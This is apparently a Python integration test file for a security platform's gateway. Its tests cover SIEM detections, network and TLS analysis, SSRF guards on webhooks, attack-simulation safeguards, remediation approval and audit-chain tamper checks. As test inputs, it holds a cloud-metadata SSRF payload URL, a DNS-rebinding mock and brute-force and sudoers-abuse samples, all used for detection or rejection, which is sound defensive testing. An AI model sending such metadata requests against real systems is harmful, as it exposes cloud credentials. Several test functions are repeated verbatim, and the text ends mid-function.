"""Integration tests for enterprise SIEM, networking, AppSec, and optional AI triage routes."""
from __future__ import annotations

from datetime import datetime, timedelta, timezone
from types import SimpleNamespace
from unittest.mock import AsyncMock, MagicMock, patch

from fastapi.testclient import TestClient

from backend_api.gateway_service import main as gateway_main
from backend_api.gateway_service.enterprise_routes import _enterprise_read_auth
from backend_api.shared.database import get_db


async def _mock_get_db():
    session = MagicMock()
    session.execute = AsyncMock()
    session.commit = AsyncMock()
    session.rollback = AsyncMock()
    session.close = AsyncMock()
    yield session


def _mock_redis():
    mock_pipe = MagicMock()
    mock_pipe.execute.return_value = [1, True]
    return mock_pipe


def _mock_db():
    db = MagicMock()
    db.query.return_value.filter.return_value.first.return_value = None
    return db


def test_enterprise_routes_require_authentication():
    gateway_main.app.dependency_overrides[get_db] = _mock_get_db
    client = TestClient(gateway_main.app)
    try:
        with patch.object(gateway_main, "SessionLocal", return_value=_mock_db()), patch.object(
            gateway_main.redis_client, "pipeline", return_value=_mock_redis()
        ):
            response = client.post("/api/enterprise/ai/triage", json={"title": "Test"})
        assert response.status_code == 401
    finally:
        gateway_main.app.dependency_overrides.pop(get_db, None)


def test_enterprise_network_appsec_siem_and_ai_triage_endpoints():
    fake_user = SimpleNamespace(tenant_id="tenant-ent-1", username="analyst", role="admin")
    gateway_main.app.dependency_overrides[_enterprise_read_auth] = lambda: fake_user
    client = TestClient(gateway_main.app)
    try:
        with patch.object(gateway_main, "SessionLocal", return_value=_mock_db()), patch.object(
            gateway_main.redis_client, "pipeline", return_value=_mock_redis()
        ):
            base = datetime(2026, 12, 1, 10, 0, 0, tzinfo=timezone.utc)
            net_resp = client.post(
                "/api/enterprise/network/analyze",
                json={
                    "flows": [
                        {
                            "src_ip": "10.0.1.5",
                            "dst_ip": "198.51.100.42",
                            "dst_port": 443,
                            "timestamp": (base + timedelta(seconds=i * 30)).isoformat(),
                        }
                        for i in range(6)
                    ]
                },
            )
            assert net_resp.status_code == 200
            net_data = net_resp.json()["data"]
            assert net_data["finding_count"] == 1
            assert net_data["tenant_id"] == "tenant-ent-1"

            appsec_resp = client.post(
                "/api/enterprise/appsec/posture",
                json={
                    "endpoints": [
                        {"method": "GET", "path": "/api/public-leak", "requires_auth": False, "tenant_scoped": False}
                    ],
                    "sample_target": "POST /api/fetch",
                    "sample_payload": "http://169.254.169.254/latest/meta-data/",
                },
            )
            assert appsec_resp.status_code == 200
            appsec_data = appsec_resp.json()["data"]
            assert appsec_data["score"] < 100
            assert any(f["category"] == "ssrf_risk" for f in appsec_data["payload_findings"])

            siem_resp = client.post(
                "/api/enterprise/siem/evaluate",
                json={
                    "records": [
                        {
                            "eventSource": "iam.amazonaws.com",
                            "eventName": "AttachRolePolicy",
                            "sourceIPAddress": "203.0.113.5",
                            "userIdentity": {"userName": "ci-user"},
                        }
                    ]
                },
            )
            assert siem_resp.status_code == 200
            siem_data = siem_resp.json()["data"]
            assert siem_data["detection_count"] == 1
            assert siem_data["detections"][0]["rule_id"] == "sigma-aws-iam-priv-esc"

            logs_resp = client.get("/api/enterprise/siem/logs?q=AttachRolePolicy")
            assert logs_resp.status_code == 200
            assert logs_resp.json()["data"]["total_matching"] >= 1

            rules_resp = client.get("/api/enterprise/siem/rules")
            assert rules_resp.status_code == 200
            assert len(rules_resp.json()["data"]["rules"]) >= 3

            create_rule_resp = client.post(
                "/api/enterprise/siem/rules",
                json={
                    "rule_id": "custom-sudo-abuse",
                    "title": "Custom Sudoers Modification",
                    "severity": "critical",
                    "mitre_technique": "T1548.003",
                    "field_contains": {"message": "sudoers"},
                },
            )
            assert create_rule_resp.status_code == 201

            custom_eval = client.post(
                "/api/enterprise/siem/evaluate",
                json={"records": ["web-01 sudo: user edited /etc/sudoers"]},
            )
            assert custom_eval.status_code == 200
            assert any(d["rule_id"] == "custom-sudo-abuse" for d in custom_eval.json()["data"]["detections"])

            del_rule_resp = client.delete("/api/enterprise/siem/rules/custom-sudo-abuse")
            assert del_rule_resp.status_code == 200

            triage_resp = client.post(
                "/api/enterprise/ai/triage",
                json={"title": "C2 Beacon", "severity": "critical", "mitre_technique": "T1071.001", "ai_enabled": False},
            )
            assert triage_resp.status_code == 200
            triage_data = triage_resp.json()["data"]
            assert triage_data["priority"] == "P1"
            assert triage_data["ai_enabled"] is False
            assert triage_data["recommended_action"] == "block_indicator"

            cloud_resp = client.post(
                "/api/enterprise/cloud/posture",
                json={
                    "resources": [
                        {
                            "provider": "aws",
                            "resource_type": "s3_bucket",
                            "resource_id": "public-bucket",
                            "public_access": True,
                            "encrypted": False,
                        }
                    ]
                },
            )
            assert cloud_resp.status_code == 200
            assert cloud_resp.json()["data"]["score"] == 60
            assert cloud_resp.json()["data"]["grade"] == "C"

            key_resp = client.post("/api/enterprise/metering/keys", json={"name": "k8s-fluentbit"})
            assert key_resp.status_code == 201
            key_id = key_resp.json()["data"]["key_id"]
            raw_token = key_resp.json()["data"]["token"]
            assert raw_token.startswith("pn_ing_")

            ship_resp = client.post(
                "/api/enterprise/siem/ship",
                headers={"X-Tenant-ID": "tenant-ent-1", "X-PhantomNet-Ingest-Key": raw_token},
                json={"records": ["web-02 sshd[99]: Failed password for root from 198.51.100.88"]},
            )
            assert ship_resp.status_code == 200
            assert ship_resp.json()["data"]["detection_count"] == 1

            usage_resp = client.get("/api/enterprise/metering/usage")
            assert usage_resp.status_code == 200
            assert usage_resp.json()["data"]["usage"]["siem_events_ingested"] >= 3

            rev_resp = client.delete(f"/api/enterprise/metering/keys/{key_id}")
            assert rev_resp.status_code == 200

            bad_ship = client.post(
                "/api/enterprise/siem/ship",
                headers={"X-Tenant-ID": "tenant-ent-1", "X-PhantomNet-Ingest-Key": raw_token},
                json={"records": ["test"]},
            )
            assert bad_ship.status_code == 401

            summary_resp = client.get("/api/enterprise/posture/summary")
            assert summary_resp.status_code == 200
            assert summary_resp.json()["data"]["siem"]["active_rule_count"] >= 3

            tls_resp = client.post(
                "/api/enterprise/network/tls-scan",
                json={
                    "tls_sessions": [
                        {
                            "src_ip": "10.0.1.5",
                            "dst_ip": "198.51.100.77",
                            "ja3_hash": "e7d705a3286e19ea42f587b344ee6865",
                            "tls_version": "TLSv1.0",
                        }
                    ]
                },
            )
            assert tls_resp.status_code == 200
            assert tls_resp.json()["data"]["finding_count"] == 2

            ssrf_wh = client.post(
                "/api/enterprise/integrations/webhooks",
                json={
                    "name": "bad-ssrf",
                    "provider": "custom_webhook",
                    "url": "http://169.254.169.254/latest/meta-data/",
                    "signing_secret": "secret-key-1234",
                },
            )
            assert ssrf_wh.status_code == 400

            good_wh = client.post(
                "/api/enterprise/integrations/webhooks",
                json={
                    "name": "soc-slack",
                    "provider": "slack",
                    "url": "https://hooks.slack.com/services/T000/B000/XXXX",
                    "signing_secret": "secret-key-1234",
                },
            )
            assert good_wh.status_code == 201
            wh_id = good_wh.json()["data"]["webhook_id"]

            list_wh = client.get("/api/enterprise/integrations/webhooks")
            assert list_wh.status_code == 200
            assert any(w["webhook_id"] == wh_id for w in list_wh.json()["data"]["webhooks"])

            del_wh = client.delete(f"/api/enterprise/integrations/webhooks/{wh_id}")
            assert del_wh.status_code == 200

            anc = client.post(
                "/api/enterprise/blockchain/anchor",
                json={"artifact_id": "ev-1", "payload_sha256": "a" * 64, "category": "forensic_evidence"},
            )
            assert anc.status_code == 201
            chain = client.get("/api/enterprise/blockchain/chain")
            assert chain.status_code == 200
            assert chain.json()["data"]["chain_valid"] is True
            assert chain.json()["data"]["length"] >= 1
    finally:
        gateway_main.app.dependency_overrides.pop(_enterprise_read_auth, None)


def test_webhook_test_endpoint_and_dns_ssrf_guard(monkeypatch):
    from backend_api.gateway_service import main as gateway_main
    from backend_api.gateway_service.enterprise_routes import _enterprise_read_auth
    from backend_api.security import webhook_guard

    with monkeypatch.context() as m:
        m.setattr(
            webhook_guard.socket,
            "getaddrinfo",
            lambda host, port=None: [(2, 1, 6, "", ("127.0.0.1", 0))]
            if host == "rebind.example.com"
            else [(2, 1, 6, "", ("93.184.216.34", 0))],
        )
        ok_rebind, reason = webhook_guard.validate_outbound_webhook_url("https://rebind.example.com/hook")
        assert ok_rebind is False
        assert "non-public IP" in reason

    monkeypatch.setattr(
        "backend_api.gateway_service.enterprise_routes.deliver_signed_webhook",
        lambda **kwargs: {
            "delivered": True,
            "status_code": 200,
            "error": None,
            "timestamp": 1700000000,
            "signature": "v1=abc123",
        },
    )

    fake_user = SimpleNamespace(tenant_id="tenant-ent-1", username="analyst", role="admin")
    gateway_main.app.dependency_overrides[get_db] = _mock_get_db
    gateway_main.app.dependency_overrides[_enterprise_read_auth] = lambda: fake_user
    try:
        with patch.object(gateway_main, "SessionLocal", return_value=_mock_db()), patch.object(
            gateway_main.redis_client, "pipeline", return_value=_mock_redis()
        ):
            client = TestClient(gateway_main.app)
            reg = client.post(
                "/api/enterprise/integrations/webhooks",
                json={
                    "name": "test-target",
                    "provider": "slack",
                    "url": "https://hooks.slack.com/services/T1/B1/X1",
                    "signing_secret": "supersecret123",
                },
            )
            assert reg.status_code == 201
            wh_id = reg.json()["data"]["webhook_id"]

            tested = client.post(f"/api/enterprise/integrations/webhooks/{wh_id}/test")
            assert tested.status_code == 200
            data = tested.json()["data"]
            assert data["delivered"] is True
            assert data["status_code"] == 200
            assert data["signature"] == "v1=abc123"
    finally:
        gateway_main.app.dependency_overrides.pop(_enterprise_read_auth, None)
        gateway_main.app.dependency_overrides.pop(get_db, None)


def test_governed_bas_scenarios_and_safeguards():
    fake_user = SimpleNamespace(tenant_id="tenant-bas-1", username="analyst", role="admin")
    gateway_main.app.dependency_overrides[get_db] = _mock_get_db
    gateway_main.app.dependency_overrides[_enterprise_read_auth] = lambda: fake_user
    try:
        with patch.object(gateway_main, "SessionLocal", return_value=_mock_db()), patch.object(
            gateway_main.redis_client, "pipeline", return_value=_mock_redis()
        ):
            client = TestClient(gateway_main.app)
            sc = client.get("/api/enterprise/bas/scenarios")
            assert sc.status_code == 200
            assert len(sc.json()["data"]["scenarios"]) >= 5

            unauth = client.post(
                "/api/enterprise/bas/simulate",
                json={"scenario_id": "BAS-AUTH-001", "target_scope": "lab-endpoint-01", "authorized": False},
            )
            assert unauth.status_code == 400

            live_blocked = client.post(
                "/api/enterprise/bas/simulate",
                json={"scenario_id": "BAS-AUTH-001", "target_scope": "prod-db.company.com", "authorized": True},
            )
            assert live_blocked.status_code == 400

            ok_sim = client.post(
                "/api/enterprise/bas/simulate",
                json={"scenario_id": "BAS-DNS-001", "target_scope": "lab-endpoint-01", "authorized": True},
            )
            assert ok_sim.status_code == 200
            data = ok_sim.json()["data"]
            assert data["audit_block"]["category"] == "bas_validation"
            assert data["audit_block"]["index"] >= 1
    finally:
        gateway_main.app.dependency_overrides.pop(_enterprise_read_auth, None)
        gateway_main.app.dependency_overrides.pop(get_db, None)


def test_governed_endpoint_remediation_lifecycle():
    fake_user = SimpleNamespace(tenant_id="tenant-rem-1", username="analyst", role="admin")
    gateway_main.app.dependency_overrides[get_db] = _mock_get_db
    gateway_main.app.dependency_overrides[_enterprise_read_auth] = lambda: fake_user
    try:
        with patch.object(gateway_main, "SessionLocal", return_value=_mock_db()), patch.object(
            gateway_main.redis_client, "pipeline", return_value=_mock_redis()
        ):
            client = TestClient(gateway_main.app)
            prop = client.post(
                "/api/enterprise/remediation/actions",
                json={
                    "agent_id": "agent-lab-01",
                    "action_type": "flush_dns_cache",
                    "reason": "Suspicious DNS tunneling indicator on lab host",
                },
            )
            assert prop.status_code == 201
            action_id = prop.json()["data"]["action"]["action_id"]
            assert prop.json()["data"]["action"]["status"] == "pending_approval"

            app_resp = client.post(f"/api/enterprise/remediation/actions/{action_id}/approve")
            assert app_resp.status_code == 200
            assert app_resp.json()["data"]["action"]["status"] == "executed"
            assert app_resp.json()["data"]["action"]["audit_block_hash"]

            rb_resp = client.post(f"/api/enterprise/remediation/actions/{action_id}/rollback")
            assert rb_resp.status_code == 200
            assert rb_resp.json()["data"]["action"]["status"] == "rolled_back"
    finally:
        gateway_main.app.dependency_overrides.pop(_enterprise_read_auth, None)
        gateway_main.app.dependency_overrides.pop(get_db, None)


def test_deception_honeypot_ingest_and_audit_chain():
    fake_user = SimpleNamespace(tenant_id="tenant-hp-1", username="analyst", role="admin")
    gateway_main.app.dependency_overrides[get_db] = _mock_get_db
    gateway_main.app.dependency_overrides[_enterprise_read_auth] = lambda: fake_user
    try:
        with patch.object(gateway_main, "SessionLocal", return_value=_mock_db()), patch.object(
            gateway_main.redis_client, "pipeline", return_value=_mock_redis()
        ):
            client = TestClient(gateway_main.app)
            ing = client.post(
                "/api/enterprise/deception/ingest",
                json={
                    "honeypot_id": "decoy-ssh-01",
                    "honeypot_type": "ssh",
                    "src_ip": "198.51.100.77",
                    "dst_port": 22,
                    "payload": "root login attempt",
                },
            )
            assert ing.status_code == 201
            data = ing.json()["data"]
            assert data["event"]["source_ip"] == "198.51.100.77"
            assert data["audit_block"]["category"] == "deception_canary"

            ev_list = client.get("/api/enterprise/deception/events")
            assert ev_list.status_code == 200
            assert ev_list.json()["data"]["count"] >= 1
    finally:
        gateway_main.app.dependency_overrides.pop(_enterprise_read_auth, None)
        gateway_main.app.dependency_overrides.pop(get_db, None)


def test_compliance_audit_export_and_blockchain_anchor():
    fake_user = SimpleNamespace(tenant_id="tenant-exp-1", username="analyst", role="admin")
    gateway_main.app.dependency_overrides[get_db] = _mock_get_db
    gateway_main.app.dependency_overrides[_enterprise_read_auth] = lambda: fake_user
    try:
        with patch.object(gateway_main, "SessionLocal", return_value=_mock_db()), patch.object(
            gateway_main.redis_client, "pipeline", return_value=_mock_redis()
        ):
            client = TestClient(gateway_main.app)
            exp = client.get("/api/enterprise/compliance/export")
            assert exp.status_code == 200
            data = exp.json()["data"]
            assert len(data["bundle_sha256"]) == 64
            assert data["audit_block"]["category"] == "compliance_audit_export"
            assert data["bundle"]["frameworks"]["soc2"]["score"] >= 0
    finally:
        gateway_main.app.dependency_overrides.pop(_enterprise_read_auth, None)
        gateway_main.app.dependency_overrides.pop(get_db, None)


def test_network_traffic_and_server_integrations():
    fake_user = SimpleNamespace(tenant_id="tenant-net-1", username="analyst", role="admin")
    gateway_main.app.dependency_overrides[get_db] = _mock_get_db
    gateway_main.app.dependency_overrides[_enterprise_read_auth] = lambda: fake_user
    try:
        with patch.object(gateway_main, "SessionLocal", return_value=_mock_db()), patch.object(
            gateway_main.redis_client, "pipeline", return_value=_mock_redis()
        ):
            client = TestClient(gateway_main.app)
            hb = client.post(
                "/api/enterprise/siem/evaluate",
                json={
                    "records": [
                        '{"event_type":"agent_heartbeat","agent_id":"agent-edge-1","hostname":"edge-1","os_family":"linux","ip_address":"16.179.197.236","inbound_connections":14,"outbound_connections":7,"rx_bytes":1048576,"tx_bytes":524288}'
                    ],
                    "persist": True,
                },
            )
            assert hb.status_code == 200

            traf = client.get("/api/enterprise/network/traffic")
            assert traf.status_code == 200
            tdata = traf.json()["data"]
            assert tdata["totals"]["inbound_connections"] >= 14
            assert tdata["totals"]["outbound_connections"] >= 7
            assert len(tdata["series"]) >= 1

            srv = client.post(
                "/api/enterprise/integrations/servers",
                json={
                    "name": "edge-node",
                    "hostname": "ip-172-31-35-95",
                    "ip_address": "16.179.197.236",
                    "os_family": "linux",
                    "environment": "production",
                },
            )
            assert srv.status_code == 201
            sid = srv.json()["data"]["server"]["server_id"]
            assert "phantomnet_agent.shipper" in srv.json()["data"]["install_command"]

            lst = client.get("/api/enterprise/integrations/servers")
            assert lst.status_code == 200
            assert any(s["server_id"] == sid for s in lst.json()["data"]["servers"])

            dlt = client.delete(f"/api/enterprise/integrations/servers/{sid}")
            assert dlt.status_code == 200
    finally:
        gateway_main.app.dependency_overrides.pop(_enterprise_read_auth, None)
        gateway_main.app.dependency_overrides.pop(get_db, None)


def test_blockchain_chain_tamper_detection():
    from backend_api.gateway_service import enterprise_routes

    fake_user = SimpleNamespace(tenant_id="tenant-tamper-1", username="analyst", role="admin")
    gateway_main.app.dependency_overrides[get_db] = _mock_get_db
    gateway_main.app.dependency_overrides[_enterprise_read_auth] = lambda: fake_user
    try:
        with patch.object(gateway_main, "SessionLocal", return_value=_mock_db()), patch.object(
            gateway_main.redis_client, "pipeline", return_value=_mock_redis()
        ):
            client = TestClient(gateway_main.app)
            b1 = client.post(
                "/api/enterprise/blockchain/anchor",
                json={"artifact_id": "art-1", "payload_sha256": "c" * 64, "category": "forensic_evidence"},
            )
            assert b1.status_code == 201

            ok_chain = client.get("/api/enterprise/blockchain/chain")
            assert ok_chain.status_code == 200
            assert ok_chain.json()["data"]["chain_valid"] is True
            assert ok_chain.json()["data"]["tampered_blocks"] == []

            # Simulate tampering in stored block payload
            with enterprise_routes._SIEM_LOG_LOCK:
                enterprise_routes._AUDIT_CHAIN_BLOCKS["tenant-tamper-1"][0]["payload_sha256"] = "d" * 64

            bad_chain = client.get("/api/enterprise/blockchain/chain")
            assert bad_chain.status_code == 200
            assert bad_chain.json()["data"]["chain_valid"] is False
            assert 1 in bad_chain.json()["data"]["tampered_blocks"]
    finally:
        gateway_main.app.dependency_overrides.pop(_enterprise_read_auth, None)
        gateway_main.app.dependency_overrides.pop(get_db, None)


def test_governed_bas_scenarios_and_safeguards():
    fake_user = SimpleNamespace(tenant_id="tenant-bas-1", username="analyst", role="admin")
    gateway_main.app.dependency_overrides[get_db] = _mock_get_db
    gateway_main.app.dependency_overrides[_enterprise_read_auth] = lambda: fake_user
    try:
        with patch.object(gateway_main, "SessionLocal", return_value=_mock_db()), patch.object(
            gateway_main.redis_client, "pipeline", return_value=_mock_redis()
        ):
            client = TestClient(gateway_main.app)
            sc = client.get("/api/enterprise/bas/scenarios")
            assert sc.status_code == 200
            assert len(sc.json()["data"]["scenarios"]) >= 5

            unauth = client.post(
                "/api/enterprise/bas/simulate",
                json={"scenario_id": "BAS-AUTH-001", "target_scope": "lab-endpoint-01", "authorized": False},
            )
            assert unauth.status_code == 400

            live_blocked = client.post(
                "/api/enterprise/bas/simulate",
                json={"scenario_id": "BAS-AUTH-001", "target_scope": "prod-db.company.com", "authorized": True},
            )
            assert live_blocked.status_code == 400

            ok_sim = client.post(
                "/api/enterprise/bas/simulate",
                json={"scenario_id": "BAS-DNS-001", "target_scope": "lab-endpoint-01", "authorized": True},
            )
            assert ok_sim.status_code == 200
            data = ok_sim.json()["data"]
            assert data["audit_block"]["category"] == "bas_validation"
            assert data["audit_block"]["index"] >= 1
    finally:
        gateway_main.app.dependency_overrides.pop(_enterprise_read_auth, None)
        gateway_main.app.dependency_overrides.pop(get_db, None)


def test_governed_endpoint_remediation_lifecycle():
    fake_user = SimpleNamespace(tenant_id="tenant-rem-1", username="analyst", role="admin")
    gateway_main.app.dependency_overrides[get_db] = _mock_get_db
    gateway_main.app.dependency_overrides[_enterprise_read_auth] = lambda: fake_user
    try:
        with patch.object(gateway_main, "SessionLocal", return_value=_mock_db()), patch.object(
            gateway_main.redis_client, "pipeline", return_value=_mock_redis()
        ):
            client = TestClient(gateway_main.app)
            prop = client.post(
                "/api/enterprise/remediation/actions",
                json={
                    "agent_id": "agent-lab-01",
                    "action_type": "flush_dns_cache",
                    "reason": "Suspicious DNS tunneling indicator on lab host",
                },
            )
            assert prop.status_code == 201
            action_id = prop.json()["data"]["action"]["action_id"]
            assert prop.json()["data"]["action"]["status"] == "pending_approval"

            app_resp = client.post(f"/api/enterprise/remediation/actions/{action_id}/approve")
            assert app_resp.status_code == 200
            assert app_resp.json()["data"]["action"]["status"] == "executed"
            assert app_resp.json()["data"]["action"]["audit_block_hash"]

            rb_resp = client.post(f"/api/enterprise/remediation/actions/{action_id}/rollback")
            assert rb_resp.status_code == 200
            assert rb_resp.json()["data"]["action"]["status"] == "rolled_back"
    finally:
        gateway_main.app.dependency_overrides.pop(_enterprise_read_auth, None)
        gateway_main.app.dependency_overrides.pop(get_db, None)


def test_deception_honeypot_ingest_and_audit_chain():
    fake_user = SimpleNamespace(tenant_id="tenant-hp-1", username="analyst", role="admin")
    gateway_main.app.dependency_overrides[get_db] = _mock_get_db
    gateway_main.app.dependency_overrides[_enterprise_read_auth] = lambda: fake_user
    try:
        with patch.object(gateway_main, "SessionLocal", return_value=_mock_db()), patch.object(
            gateway_main.redis_client, "pipeline", return_value=_mock_redis()
        ):
            client = TestClient(gateway_main.app)
            ing = client.post(
                "/api/enterprise/deception/ingest",
                json={
                    "honeypot_id": "decoy-ssh-01",
                    "honeypot_type": "ssh",
                    "src_ip": "198.51.100.77",
                    "dst_port": 22,
                    "payload": "root login attempt",
                },
            )
            assert ing.status_code == 201
            data = ing.json()["data"]
            assert data["event"]["source_ip"] == "198.51.100.77"
            assert data["audit_block"]["category"] == "deception_canary"

            ev_list = client.get("/api/enterprise/deception/events")
            assert ev_list.status_code == 200
            assert ev_list.json()["data"]["count"] >= 1
    finally:
        gateway_main.app.dependency_overrides.pop(_enterprise_read_auth, None)
        gateway_main.app.dependency_overrides.pop(get_db, None)


def test_compliance_audit_export_and_blockchain_anchor():
    fake_user = SimpleNamespace(tenant_id="tenant-exp-1", username="analyst", role="admin")
    gateway_main.app.dependency_overrides[get_db] = _mock_get_db
    gateway_main.app.dependency_overrides[_enterprise_read_auth] = lambda: fake_user
    try:
        with patch.object(gateway_main, "SessionLocal", return_value=_mock_db()), patch.object(
            gateway_main.redis_client, "pipeline", return_value=_mock_redis()
        ):
            client = TestClient(gateway_main.app)
            exp = client.get("/api/enterprise/compliance/export")
            assert exp.status_code == 200
            data = exp.json()["data"]
            assert len(data["bundle_sha256"]) == 64
            assert data["audit_block"]["category"] == "compliance_audit_export"
            assert data["bundle"]["frameworks"]["soc2"]["score"] >= 0
    finally:
        gateway_main.app.dependency_overrides.pop(_enterprise_read_auth, None)
        gateway_main.app.dependency_overrides.pop(get_db, None)


def test_network_traffic_and_server_integrations():
    fake_user = SimpleNamespace(tenant_id="tenant-net-1", username="analyst", role="admin")
    gateway_main.app.dependency_overrides[get_db] = _mock_get_db
    gateway_main.app.dependency_overrides[_enterprise_read_auth] = lambda: fake_user
    try:
        with patch.object(gateway_main, "SessionLocal", return_value=_mock_db()), patch.object(
            gateway_main.redis_client, "pipeline", return_value=_mock_redis()
        ):
            client = TestClient(gateway_main.app)
            hb = client.post(
                "/api/enterprise/siem/evaluate",
                json={
                    "records": [
                        '{"event_type":"agent_heartbeat","agent_id":"agent-edge-1","hostname":"edge-1","os_family":"linux","ip_address":"16.179.197.236","inbound_connections":14,"outbound_connections":7,"rx_bytes":1048576,"tx_bytes":524288}'
                    ],
                    "persist": True,
                },
            )
            assert hb.status_code == 200

            traf = client.get("/api/enterprise/network/traffic")
            assert traf.status_code == 200
            tdata = traf.json()["data"]
            assert tdata["totals"]["inbound_connections"] >= 14
            assert tdata["totals"]["outbound_connections"] >= 7
            assert len(tdata["series"]) >= 1

            srv = client.post(
                "/api/enterprise/integrations/servers",
                json={
                    "name": "edge-node",
                    "hostname": "ip-172-31-35-95",
                    "ip_address": "16.179.197.236",
                    "os_family": "linux",
                    "environment": "production",
                },
            )
            assert srv.status_code == 201
            sid = srv.json()["data"]["server"]["server_id"]
            assert "phantomnet_agent.shipper" in srv.json()["data"]["install_command"]

            lst = client.get("/api/enterprise/integrations/servers")
            assert lst.status_code == 200
            assert any(s["server_id"] == sid for s in lst.json()["data"]["servers"])

            dlt = client.delete(f"/api/enterprise/integrations/servers/{sid}")
            assert dlt.status_code == 200
    finally:
        gateway_main.app.dependency_overrides.pop(_enterprise_read_auth, None)
        gateway_main.app.dependency_overrides.pop(get_db, None)


def test_siem_evaluate_dispatches_webhook_on_high_severity_detection(monkeypatch):
    from backend_api.gateway_service import enterprise_routes

    sent_calls = []
    monkeypatch.setattr(
        enterprise_routes,
        "deliver_signed_webhook",
        lambda **kwargs: sent_calls.append(kwargs) or {"delivered": True, "status_code": 200},
    )
    with enterprise_routes._SIEM_LOG_LOCK:
        enterprise_routes._WEBHOOK_CONNECTORS["tenant-dispatch-1"]["wh-1"] = {
            "webhook_id": "wh-1",
            "name": "soc-alerts",
            "provider": "slack",
            "url": "https://hooks.slack.com/services/T1/B1/X1",
            "secret_digest": "digest-1",
            "created_at": "2026-12-04T00:00:00Z",
        }

    low_det = SimpleNamespace(rule_id="r-low", title="Info", severity="info", mitre_technique="T1082")
    assert enterprise_routes._dispatch_detection_webhooks("tenant-dispatch-1", [low_det]) == 0
    assert len(sent_calls) == 0

    enterprise_routes._send_webhook_batch(
        enterprise_routes._load_tenant_webhooks("tenant-dispatch-1"),
        {"event": "phantomnet.siem.detection", "tenant_id": "tenant-dispatch-1", "detection_count": 1},
    )
    assert len(sent_calls) == 1
    assert sent_calls[0]["event_payload"]["webhook_id"] == "wh-1"

    crit_det = SimpleNamespace(rule_id="r-crit", title="Brute Force", severity="critical", mitre_technique="T1110")
    assert enterprise_routes._dispatch_detection_webhooks("tenant-dispatch-1", [crit_det]) == 1


def test_persistent_segmentation_policies_and_webhook_formatting():
    from backend_api.security.webhook_guard import format_webhook_payload

    slack_body = format_webhook_payload(
        provider="slack",
        event_payload={"event": "phantomnet.siem.detection", "tenant_id": "t1", "detection_count": 2},
    )
    assert "text" in slack_body and slack_body["phantomnet"]["detection_count"] == 2

    pd_body = format_webhook_payload(
        provider="pagerduty",
        event_payload={"event": "phantomnet.siem.detection", "tenant_id": "t1", "detection_count": 2},
    )
    assert pd_body["event_action"] == "trigger"
    assert pd_body["payload"]["severity"] == "critical"

    fake_user = SimpleNamespace(tenant_id="tenant-seg-1", username="analyst", role="admin")
    gateway_main.app.dependency_overrides[get_db] = _mock_get_db
    gateway_main.app.dependency_overrides[_enterprise_read_auth] = lambda: fake_user
    try:
        with patch.object(gateway_main, "SessionLocal", return_value=_mock_db()), patch.object(
            gateway_main.redis_client, "pipeline", return_value=_mock_redis()
        ):
            client = TestClient(gateway_main.app)
            created = client.post(
                "/api/enterprise/network/policies",
                json={"src_zone": "app", "dst_zone": "db", "allowed_ports": [5432]},
            )
            assert created.status_code == 201
            pid = created.json()["data"]["policy"]["policy_id"]

            listed = client.get("/api/enterprise/network/policies")
            assert listed.status_code == 200
            assert any(p["policy_id"] == pid for p in listed.json()["data"]["policies"])

            # /network/analyze auto-loads saved tenant segmentation policies when omitted
            analyzed = client.post(
                "/api/enterprise/network/analyze",
                json={
                    "flows": [
                        {
                            "src_ip": "10.0.0.5",
                            "dst_ip": "10.0.1.10",
                            "dst_port": 22,
                            "protocol": "TCP",
                            "src_zone": "app",
                            "dst_zone": "db",
                        }
                    ]
                },
            )
            assert analyzed.status_code == 200
            assert any(f["finding_type"] == "microsegmentation_violation" for f in analyzed.json()["data"]["findings"])

            deleted = client.delete(f"/api/enterprise/network/policies/{pid}")
            assert deleted.status_code == 200
    finally:
        gateway_main.app.dependency_overrides.pop(_enterprise_read_auth, None)
        gateway_main.app.dependency_overrides.pop(get_db, None)


def test_governed_bas_scenarios_and_safeguards():
    fake_user = SimpleNamespace(tenant_id="tenant-bas-1", username="analyst", role="admin")
    gateway_main.app.dependency_overrides[get_db] = _mock_get_db
    gateway_main.app.dependency_overrides[_enterprise_read_auth] = lambda: fake_user
    try:
        with patch.object(gateway_main, "SessionLocal", return_value=_mock_db()), patch.object(
            gateway_main.redis_client, "pipeline", return_value=_mock_redis()
        ):
            client = TestClient(gateway_main.app)
            sc = client.get("/api/enterprise/bas/scenarios")
            assert sc.status_code == 200
            assert len(sc.json()["data"]["scenarios"]) >= 5

            unauth = client.post(
                "/api/enterprise/bas/simulate",
                json={"scenario_id": "BAS-AUTH-001", "target_scope": "lab-endpoint-01", "authorized": False},
            )
            assert unauth.status_code == 400

            live_blocked = client.post(
                "/api/enterprise/bas/simulate",
                json={"scenario_id": "BAS-AUTH-001", "target_scope": "prod-db.company.com", "authorized": True},
            )
            assert live_blocked.status_code == 400

            ok_sim = client.post(
                "/api/enterprise/bas/simulate",
                json={"scenario_id": "BAS-DNS-001", "target_scope": "lab-endpoint-01", "authorized": True},
            )
            assert ok_sim.status_code == 200
            data = ok_sim.json()["data"]
            assert data["audit_block"]["category"] == "bas_validation"
            assert data["audit_block"]["index"] >= 1
    finally:
        gateway_main.app.dependency_overrides.pop(_enterprise_read_auth, None)
        gateway_main.app.dependency_overrides.pop(get_db, None)


def test_governed_endpoint_remediation_lifecycle():
    fake_user = SimpleNamespace(tenant_id="tenant-rem-1", username="analyst", role="admin")
    gateway_main.app.dependency_overrides[get_db] = _mock_get_db
    gateway_main.app.dependency_overrides[_enterprise_read_auth] = lambda: fake_user
    try:
        with patch.object(gateway_main, "SessionLocal", return_value=_mock_db()), patch.object(
            gateway_main.redis_client, "pipeline", return_value=_mock_redis()
        ):
            client = TestClient(gateway_main.app)
            prop = client.post(
                "/api/enterprise/remediation/actions",
                json={
                    "agent_id": "agent-lab-01",
                    "action_type": "flush_dns_cache",
                    "reason": "Suspicious DNS tunneling indicator on lab host",
                },
            )
            assert prop.status_code == 201
            action_id = prop.json()["data"]["action"]["action_id"]
            assert prop.json()["data"]["action"]["status"] == "pending_approval"

            app_resp = client.post(f"/api/enterprise/remediation/actions/{action_id}/approve")
            assert app_resp.status_code == 200
            assert app_resp.json()["data"]["action"]["status"] == "executed"
            assert app_resp.json()["data"]["action"]["audit_block_hash"]

            rb_resp = client.post(f"/api/enterprise/remediation/actions/{action_id}/rollback")
            assert rb_resp.status_code == 200
            assert rb_resp.json()["data"]["action"]["status"] == "rolled_back"
    finally:
        gateway_main.app.dependency_overrides.pop(_enterprise_read_auth, None)
        gateway_main.app.dependency_overrides.pop(get_db, None)


def test_deception_honeypot_ingest_and_audit_chain():
    fake_user = SimpleNamespace(tenant_id="tenant-hp-1", username="analyst", role="admin")
    gateway_main.app.dependency_overrides[get_db] = _mock_get_db
